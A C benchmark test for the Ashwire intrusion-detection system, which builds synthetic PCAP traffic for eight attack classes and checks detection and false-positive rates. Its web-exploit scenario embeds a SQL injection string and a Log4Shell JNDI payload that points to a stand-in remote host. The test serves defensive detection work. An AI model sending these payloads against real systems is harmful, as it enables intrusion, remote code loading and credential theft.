/*
 * test_faz5_benchmark.c — Automated Attack PCAP Benchmark & Regression Suite (Faz 5)
 *
 * Synthesizes realistic PCAP corpora modeled after CTU-13, CIC-IDS2017, and
 * Malware-Traffic-Analysis alongside an enterprise benign baseline corpus,
 * replays them through Ashwire's isolated virtual-clock PCAP sandbox, and enforces:
 *   1. True Positive Rate (TPR) across 8 distinct attack classes
 *   2. False Positive Rate (FPR) on benign enterprise traffic
 *   3. Packet-processing throughput (PPS) and mean microseconds/packet (us/pkt)
 *   4. Zero live WARDEN/Telemetry memory pollution guarantee
 */
#include "app_config.h"
#include "behavior.h"
#include "demo.h"
#include "platform.h"
#include "siphon_replay.h"
#include "storage.h"
#include "telemetry_log.h"
#include "warden.h"

#include <arpa/inet.h>
#include <assert.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

static double mono_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

static uint16_t ipv4_csum(const uint8_t *buf, size_t len) {
    uint32_t sum = 0;
    for (size_t i = 0; i + 1 < len; i += 2)
        sum += ((uint32_t)buf[i] << 8) | buf[i + 1];
    if (len & 1) sum += ((uint32_t)buf[len - 1] << 8);
    while (sum >> 16) sum = (sum & 0xFFFFu) + (sum >> 16);
    return (uint16_t)(~sum & 0xFFFFu);
}

static FILE *pcap_open_w(const char *path) {
    FILE *fp = fopen(path, "wb");
    if (!fp) return NULL;
    struct {
        uint32_t magic;
        uint16_t v_maj, v_min;
        int32_t  thiszone;
        uint32_t sigfigs, snaplen, network;
    } gh = { 0xa1b2c3d4u, 2, 4, 0, 0, 65535, 1 };
    fwrite(&gh, sizeof(gh), 1, fp);
    return fp;
}

static void pcap_write_raw(FILE *fp, uint32_t ts_sec, uint32_t ts_usec,
                           const uint8_t *frame, uint32_t flen) {
    uint32_t hdr[4] = { ts_sec, ts_usec, flen, flen };
    fwrite(hdr, sizeof(hdr), 1, fp);
    fwrite(frame, 1, flen, fp);
}

static void pcap_write_tcp(FILE *fp, uint32_t ts_sec, uint32_t ts_usec,
                           const char *src_ip, uint16_t sport,
                           const char *dst_ip, uint16_t dport,
                           uint8_t flags, const uint8_t *payload, size_t plen) {
    uint8_t frame[1600];
    if (14 + 20 + 20 + plen > sizeof(frame)) plen = sizeof(frame) - 54;
    memset(frame, 0, 54);
    frame[0] = 0x00; frame[1] = 0x11; frame[2] = 0x22; frame[3] = 0x33; frame[4] = 0x44; frame[5] = 0x55;
    frame[6] = 0x66; frame[7] = 0x77; frame[8] = 0x88; frame[9] = 0x99; frame[10] = 0xaa; frame[11] = 0xbb;
    frame[12] = 0x08; frame[13] = 0x00;

    uint16_t ip_tot = (uint16_t)(20 + 20 + plen);
    uint8_t *ip = frame + 14;
    ip[0] = 0x45;
    ip[2] = (uint8_t)(ip_tot >> 8);
    ip[3] = (uint8_t)(ip_tot & 0xFF);
    ip[8] = 64;
    ip[9] = 6;
    inet_pton(AF_INET, src_ip, ip + 12);
    inet_pton(AF_INET, dst_ip, ip + 16);
    uint16_t cs = ipv4_csum(ip, 20);
    ip[10] = (uint8_t)(cs >> 8);
    ip[11] = (uint8_t)(cs & 0xFF);

    uint8_t *tcp = ip + 20;
    tcp[0] = (uint8_t)(sport >> 8); tcp[1] = (uint8_t)(sport & 0xFF);
    tcp[2] = (uint8_t)(dport >> 8); tcp[3] = (uint8_t)(dport & 0xFF);
    tcp[12] = 0x50;
    tcp[13] = flags;
    tcp[14] = 0x40;
    if (payload && plen > 0) memcpy(tcp + 20, payload, plen);
    pcap_write_raw(fp, ts_sec, ts_usec, frame, (uint32_t)(14 + ip_tot));
}

static void pcap_write_udp(FILE *fp, uint32_t ts_sec, uint32_t ts_usec,
                           const char *src_ip, uint16_t sport,
                           const char *dst_ip, uint16_t dport,
                           const uint8_t *payload, size_t plen) {
    uint8_t frame[1600];
    if (14 + 20 + 8 + plen > sizeof(frame)) plen = sizeof(frame) - 42;
    memset(frame, 0, 42);
    frame[0] = 0x00; frame[1] = 0x11; frame[2] = 0x22; frame[3] = 0x33; frame[4] = 0x44; frame[5] = 0x55;
    frame[6] = 0x66; frame[7] = 0x77; frame[8] = 0x88; frame[9] = 0x99; frame[10] = 0xaa; frame[11] = 0xbb;
    frame[12] = 0x08; frame[13] = 0x00;

    uint16_t udp_len = (uint16_t)(8 + plen);
    uint16_t ip_tot = (uint16_t)(20 + udp_len);
    uint8_t *ip = frame + 14;
    ip[0] = 0x45;
    ip[2] = (uint8_t)(ip_tot >> 8);
    ip[3] = (uint8_t)(ip_tot & 0xFF);
    ip[8] = 64;
    ip[9] = 17;
    inet_pton(AF_INET, src_ip, ip + 12);
    inet_pton(AF_INET, dst_ip, ip + 16);
    uint16_t cs = ipv4_csum(ip, 20);
    ip[10] = (uint8_t)(cs >> 8);
    ip[11] = (uint8_t)(cs & 0xFF);

    uint8_t *udp = ip + 20;
    udp[0] = (uint8_t)(sport >> 8); udp[1] = (uint8_t)(sport & 0xFF);
    udp[2] = (uint8_t)(dport >> 8); udp[3] = (uint8_t)(dport & 0xFF);
    udp[4] = (uint8_t)(udp_len >> 8); udp[5] = (uint8_t)(udp_len & 0xFF);
    if (payload && plen > 0) memcpy(udp + 8, payload, plen);
    pcap_write_raw(fp, ts_sec, ts_usec, frame, (uint32_t)(14 + ip_tot));
}

static size_t build_dns_query(uint8_t *out, size_t cap, uint16_t txid, const char *domain) {
    if (cap < 32) return 0;
    memset(out, 0, 12);
    out[0] = (uint8_t)(txid >> 8); out[1] = (uint8_t)(txid & 0xFF);
    out[2] = 0x01; out[3] = 0x00; /* Standard query, RD=1 */
    out[5] = 0x01;                /* QDCOUNT = 1 */
    size_t pos = 12;
    const char *p = domain;
    while (*p && pos + 6 < cap) {
        const char *dot = strchr(p, '.');
        size_t l = dot ? (size_t)(dot - p) : strlen(p);
        if (l == 0 || l > 63 || pos + 1 + l + 5 > cap) break;
        out[pos++] = (uint8_t)l;
        memcpy(out + pos, p, l);
        pos += l;
        if (!dot) break;
        p = dot + 1;
    }
    out[pos++] = 0x00;
    out[pos++] = 0x00; out[pos++] = 0x01; /* QTYPE A */
    out[pos++] = 0x00; out[pos++] = 0x01; /* QCLASS IN */
    return pos;
}

static void pcap_write_arp_reply(FILE *fp, uint32_t ts_sec, uint32_t ts_usec,
                                 const uint8_t src_mac[6], const char *sender_ip,
                                 const char *target_ip) {
    uint8_t frame[60];
    memset(frame, 0, sizeof(frame));
    memset(frame, 0xFF, 6);
    memcpy(frame + 6, src_mac, 6);
    frame[12] = 0x08; frame[13] = 0x06; /* ARP */
    uint8_t *arp = frame + 14;
    arp[0] = 0x00; arp[1] = 0x01; /* Ethernet */
    arp[2] = 0x08; arp[3] = 0x00; /* IPv4 */
    arp[4] = 6; arp[5] = 4;
    arp[6] = 0x00; arp[7] = 0x02; /* ARP Reply */
    memcpy(arp + 8, src_mac, 6);
    inet_pton(AF_INET, sender_ip, arp + 14);
    memset(arp + 18, 0xFF, 6);
    inet_pton(AF_INET, target_ip, arp + 24);
    pcap_write_raw(fp, ts_sec, ts_usec, frame, 42);
}

static int run_scenario(const char *path, SiphonSandboxReport *rep) {
    memset(rep, 0, sizeof(*rep));
    return siphon_replay_sandbox(path, 0, rep);
}

int main(void) {
    char tmpdir[128];
    snprintf(tmpdir, sizeof(tmpdir), "/tmp/ashwire_bench_%d_%ld", (int)getpid(), (long)time(NULL));
    mkdir(tmpdir, 0700);
    setenv("HOME", tmpdir, 1);
    setenv("XDG_CONFIG_HOME", tmpdir, 1);
    setenv("ASHWIRE_CONFIG_DIR", tmpdir, 1);

    demo_set_active(0);
    platform_init();
    ash_config_init();
    char db_path[256];
    snprintf(db_path, sizeof(db_path), "%s/bench.db", tmpdir);
    assert(storage_init_path(db_path) == 0);
    ids_init();
    ids_set_network_range("10.90.0.0/16");
    behavior_init();
    telemetry_init();

    uint64_t live_seq_before = ids_alert_seq();
    TelemetryStats tel_before;
    telemetry_get_stats(&tel_before);

    /* =====================================================================
     * A. BENIGN ENTERPRISE BASELINE CORPUS (FPR Gate <= 2.0%)
     * ===================================================================== */
    char p_benign[256];
    snprintf(p_benign, sizeof(p_benign), "%s/benign_baseline.pcap", tmpdir);
    {
        FILE *fp = pcap_open_w(p_benign);
        assert(fp != NULL);
        uint32_t t0 = 1710000000u;
        static const char *const k_doms[] = {
            "www.google.com", "api.github.com", "cdn.cloudflare.net",
            "updates.ubuntu.com", "www.wikipedia.org", "time.cloudflare.com"
        };
        static const char *const k_dsts[] = {
            "142.250.180.14", "140.82.121.6", "104.16.132.229", "185.125.190.36"
        };
        const char *http_ok = "GET /index.html HTTP/1.1\r\nHost: example.org\r\nUser-Agent: Mozilla/5.0\r\n\r\n";
        uint32_t cur = t0;
        uint32_t prng = 0x13579BDFu;
        for (int i = 0; i < 400; i++) {
            prng = prng * 1664525u + 1013904223u;
            /* Realistic irregular human browsing: bursts (1-2s) mixed with idle gaps (5-240s) */
            uint32_t step = (prng % 5 == 0) ? (60u + (prng % 180u)) : (1u + (prng % 19u));
            cur += step;
            char sip[32];
            snprintf(sip, sizeof(sip), "10.90.1.%d", 10 + (int)((prng >> 8) % 24));
            if (i % 3 == 0) {
                uint8_t dns[128];
                size_t dl = build_dns_query(dns, sizeof(dns), (uint16_t)(1000 + i), k_doms[(prng >> 16) % 6]);
                pcap_write_udp(fp, cur, (uint32_t)((prng) % 900000), sip, (uint16_t)(41000 + (i % 500)),
                               "8.8.8.8", 53, dns, dl);
            } else if (i % 3 == 1) {
                uint8_t tls_data[512];
                size_t tlen = 40 + ((prng >> 12) % 420);
                memset(tls_data, 'A' + (i % 26), tlen);
                pcap_write_tcp(fp, cur, 10000, sip, (uint16_t)(45000 + i),
                               k_dsts[(prng >> 20) % 4], 443, 0x18, tls_data, tlen);
            } else {
                pcap_write_tcp(fp, cur, 20000, sip, (uint16_t)(47000 + i),
                               "93.184.216.34", 80, 0x18, (const uint8_t *)http_ok, strlen(http_ok));
            }
        }
        fclose(fp);
    }

    static SiphonSandboxReport rep_benign;
    assert(run_scenario(p_benign, &rep_benign) == 0);
    for (int i = 0; i < rep_benign.alert_count && i < 4; i++)
        printf("  [BENIGN-FP] %s (%s -> %s:%u)\n", rep_benign.alerts[i].sig_name,
               rep_benign.alerts[i].src_ip, rep_benign.alerts[i].dst_ip, rep_benign.alerts[i].dst_port);
    for (int i = 0; i < rep_benign.beacon_count && i < 4; i++)
        printf("  [BENIGN-BEACON-FP] %s\n", rep_benign.beacons[i]);
    double fpr = (rep_benign.packets > 0)
        ? (100.0 * (double)(rep_benign.alert_count + rep_benign.beacon_count) / (double)rep_benign.packets)
        : 0.0;

    /* =====================================================================
     * B. 8 ATTACK SCENARIOS (CTU-13 / CIC-IDS2017 / Malware-Traffic-Analysis)
     * ===================================================================== */
    int total_attacks = 0, detected_attacks = 0;

    /* 1. CIC-IDS2017: Fast TCP SYN Port Scan */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk1_syn_scan.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        for (int i = 0; i < 35; i++) {
            pcap_write_tcp(fp, 1710010000u + (uint32_t)(i / 10), (uint32_t)((i % 10) * 50000),
                           "10.90.0.50", (uint16_t)(52000 + i),
                           "10.90.0.10", (uint16_t)(1000 + i), 0x02, NULL, 0);
        }
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 1] CIC-IDS2017 Fast SYN Scan       : %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* 2. CIC-IDS2017: Slow Stealth Port Scan (8s spacing, 30 ports = 232s virtual span) */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk2_slow_scan.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        for (int i = 0; i < 30; i++) {
            pcap_write_tcp(fp, 1710020000u + (uint32_t)(i * 8), 0,
                           "10.90.0.51", (uint16_t)(53000 + i),
                           "10.90.0.11", (uint16_t)(2000 + i), 0x02, NULL, 0);
        }
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 2] CIC-IDS2017 Slow Stealth Scan   : %s (alerts=%d, span=%.0fs)\n",
               hit ? "TP" : "FN", r.alert_count, r.span_sec);
    }

    /* 3. CTU-13: Jittered C2 Beaconing (600s +/- 18% jitter over ~2.7h virtual span) */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk3_c2_beacon.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        static const int k_jit[16] = { 0, -40, 55, -25, 70, -60, 30, -15, 45, -50, 20, -35, 60, -45, 25, -10 };
        const uint8_t c2[48] = "CTU13_C2_CALLBACK_HEARTBEAT_UNIFORM_SIZE_012345";
        uint32_t ts = 1710030000u;
        for (int i = 0; i < 16; i++) {
            ts += (uint32_t)(600 + k_jit[i]);
            pcap_write_tcp(fp, ts, 0, "10.90.0.52", (uint16_t)(42000 + i),
                           "198.51.100.210", 8443, 0x02, NULL, 0);
            pcap_write_tcp(fp, ts, 20000, "10.90.0.52", (uint16_t)(42000 + i),
                           "198.51.100.210", 8443, 0x18, c2, sizeof(c2));
        }
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.beacon_count >= 1 || r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 3] CTU-13 Jittered C2 Beacon       : %s (beacons=%d, span=%.0fs)\n",
               hit ? "TP" : "FN", r.beacon_count, r.span_sec);
    }

    /* 4. CIC-IDS2017: Cleartext Credential Leakage (HTTP Basic Auth) */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk4_cleartext.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        const char *req = "GET /admin HTTP/1.1\r\nHost: intranet.local\r\nAuthorization: Basic YWRtaW46U3VwZXJTZWNyZXQxMjM=\r\n\r\n";
        pcap_write_tcp(fp, 1710040000u, 0, "10.90.0.53", 54111, "10.90.0.20", 80,
                       0x18, (const uint8_t *)req, strlen(req));
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 4] CIC-IDS2017 Cleartext Creds     : %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* 5. Malware-Traffic-Analysis: Web Exploit (Log4Shell + SQLi) */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk5_web_exploit.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        const char *sqli = "GET /search?q=1' UNION SELECT username,password FROM users-- HTTP/1.1\r\nHost: web.local\r\n\r\n";
        const char *l4j  = "GET / HTTP/1.1\r\nHost: web.local\r\nUser-Agent: ${jndi:ldap://198.51.100.99/exploit}\r\n\r\n";
        pcap_write_tcp(fp, 1710050000u, 0, "10.90.0.54", 54222, "10.90.0.21", 80,
                       0x18, (const uint8_t *)sqli, strlen(sqli));
        pcap_write_tcp(fp, 1710050001u, 0, "10.90.0.54", 54223, "10.90.0.21", 80,
                       0x18, (const uint8_t *)l4j, strlen(l4j));
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 5] MTA Web Exploit (SQLi/Log4Shell): %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* 6. CTU-13: High-Entropy DGA / DNS Tunneling Burst */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk6_dns_dga.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        static const char *const k_dga[14] = {
            "x9k2m7q4p8z1v3b6w5r8t2y4n6.badc2.biz",
            "q7w3e9r2t5y8u1i4o6p0a2s5d8.badc2.biz",
            "m4n8b2v6c1x5z9l3k7j2h6g4f8.badc2.biz",
            "p2o6i9u3y7t1r5e8w4q2a6s9d3.badc2.biz",
            "z8x4c7v2b5n9m1l6k3j8h2g5f9.badc2.biz",
            "k1j5h9g3f7d2s6a8q4w1e5r9t3.badc2.biz",
            "v6b2n8m4c7x1z5l9k3j6h8g2f4.badc2.biz",
            "r3t7y1u5i9o2p6a4s8d2f6g1h5.badc2.biz",
            "e4w8q2a6s1d5f9g3h7j2k6l4m8.badc2.biz",
            "u9i3o7p1a5s8d2f4g6h9j1k3l7.badc2.biz",
            "n2m6b1v5c9x3z7l4k8j2h6g1f5.badc2.biz",
            "t5y9u3i7o1p4a8s2d6f9g3h7j1.badc2.biz",
            "c8v2b6n1m5l9k3j7h4g8f2d6s1.badc2.biz",
            "w1e5r9t3y7u2i6o8p4a1s5d9f3.badc2.biz"
        };
        for (int i = 0; i < 14; i++) {
            uint8_t dns[192];
            size_t dl = build_dns_query(dns, sizeof(dns), (uint16_t)(2000 + i), k_dga[i]);
            pcap_write_udp(fp, 1710060000u + (uint32_t)i, 0, "10.90.0.55", (uint16_t)(55000 + i),
                           "8.8.8.8", 53, dns, dl);
        }
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 6] CTU-13 High-Entropy DNS DGA     : %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* 7. Malware-Traffic-Analysis: ARP Spoofing / MAC Flip Impersonation */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk7_arp_spoof.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        const uint8_t real_mac[6] = { 0xD4, 0xCA, 0x6D, 0x01, 0x02, 0x03 };
        const uint8_t atk_mac[6]  = { 0xDE, 0xAD, 0xBE, 0xEF, 0x99, 0x01 };
        /* Establish stable IP->MAC binding (6 baseline ARP replies >= IDS_BIND_STABLE=5), then spoof MAC */
        for (int i = 0; i < 6; i++)
            pcap_write_arp_reply(fp, 1710070000u + (uint32_t)i, 0, real_mac, "10.90.0.1", "10.90.0.10");
        pcap_write_arp_reply(fp, 1710070010u, 0, atk_mac, "10.90.0.1", "10.90.0.10");
        pcap_write_arp_reply(fp, 1710070011u, 0, atk_mac, "10.90.0.1", "10.90.0.11");
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 7] MTA ARP Spoofing / MITM         : %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* 8. CIC-IDS2017: TCP SYN Flood DoS */
    {
        total_attacks++;
        char p[256]; snprintf(p, sizeof(p), "%s/atk8_syn_flood.pcap", tmpdir);
        FILE *fp = pcap_open_w(p); assert(fp != NULL);
        for (int i = 0; i < 180; i++) {
            pcap_write_tcp(fp, 1710080000u, (uint32_t)(i * 4000),
                           "10.90.0.57", (uint16_t)(30000 + i),
                           "10.90.0.10", 80, 0x02, NULL, 0);
        }
        fclose(fp);
        static SiphonSandboxReport r;
        assert(run_scenario(p, &r) == 0);
        int hit = (r.alert_count >= 1);
        if (hit) detected_attacks++;
        printf("  [SCENARIO 8] CIC-IDS2017 TCP SYN Flood       : %s (alerts=%d)\n", hit ? "TP" : "FN", r.alert_count);
    }

    /* =====================================================================
     * C. 10,000-PACKET THROUGHPUT BENCHMARK (PPS & us/pkt)
     * ===================================================================== */
    char p_perf[256];
    snprintf(p_perf, sizeof(p_perf), "%s/perf_10k.pcap", tmpdir);
    {
        FILE *fp = pcap_open_w(p_perf);
        assert(fp != NULL);
        const uint8_t payload[64] = "ASHWIRE_BENCHMARK_MIXED_TRAFFIC_PAYLOAD_0123456789ABCDEFGHIJKLM";
        uint32_t t0 = 1710090000u;
        for (int i = 0; i < 10000; i++) {
            char sip[32];
            snprintf(sip, sizeof(sip), "10.90.5.%d", 10 + (i % 50));
            pcap_write_tcp(fp, t0 + (uint32_t)(i / 100), (uint32_t)((i % 100) * 10000),
                           sip, (uint16_t)(40000 + (i % 20000)),
                           "142.250.180.14", 443, 0x18, payload, sizeof(payload));
        }
        fclose(fp);
    }

    static SiphonSandboxReport rep_perf;
    double t_start = mono_now();
    assert(run_scenario(p_perf, &rep_perf) == 0);
    double elapsed = mono_now() - t_start;
    if (elapsed < 1e-6) elapsed = 1e-6;
    double pps = (double)rep_perf.packets / elapsed;
    double us_per_pkt = (elapsed * 1e6) / (double)(rep_perf.packets ? rep_perf.packets : 1);

    /* Verify ZERO live memory pollution across all 10 benchmark replays */
    TelemetryStats tel_after;
    telemetry_get_stats(&tel_after);
    assert(ids_alert_seq() == live_seq_before);
    assert(tel_after.total_flows_seen == tel_before.total_flows_seen);
    assert(tel_after.total_dns_seen == tel_before.total_dns_seen);

    double tpr = 100.0 * (double)detected_attacks / (double)total_attacks;
    printf("\n==================== ASHWIRE WARDEN PCAP BENCHMARK ====================\n");
    printf("  Attack Detection (TPR) : %d / %d (%.1f%%)  [SLA >= 87.5%%]\n",
           detected_attacks, total_attacks, tpr);
    printf("  Benign Corpus (FPR)    : %d / %llu (%.2f%%) [SLA <= 2.00%%]\n",
           rep_benign.alert_count + rep_benign.beacon_count,
           (unsigned long long)rep_benign.packets, fpr);
    printf("  Throughput (10K PCAP)  : %.0f pkt/s  (%.2f us/pkt) [SLA >= 3000 pkt/s]\n",
           pps, us_per_pkt);
    printf("  Sandbox Isolation      : live_seq_delta=0, telemetry_delta=0\n");
    printf("=======================================================================\n");

    assert(tpr >= 87.5);
    assert(fpr <= 2.0);
    assert(pps >= 3000.0);

    telemetry_cleanup();
    behavior_cleanup();
    ids_cleanup();
    storage_cleanup();
    platform_cleanup();

    char rm_cmd[256];
    snprintf(rm_cmd, sizeof(rm_cmd), "rm -rf %s", tmpdir);
    (void)system(rm_cmd);

    printf("[PASS] test_faz5_benchmark (TPR=%.1f%%, FPR=%.2f%%, %.0f PPS, %.2f us/pkt)\n",
           tpr, fpr, pps, us_per_pkt);
    return 0;
}
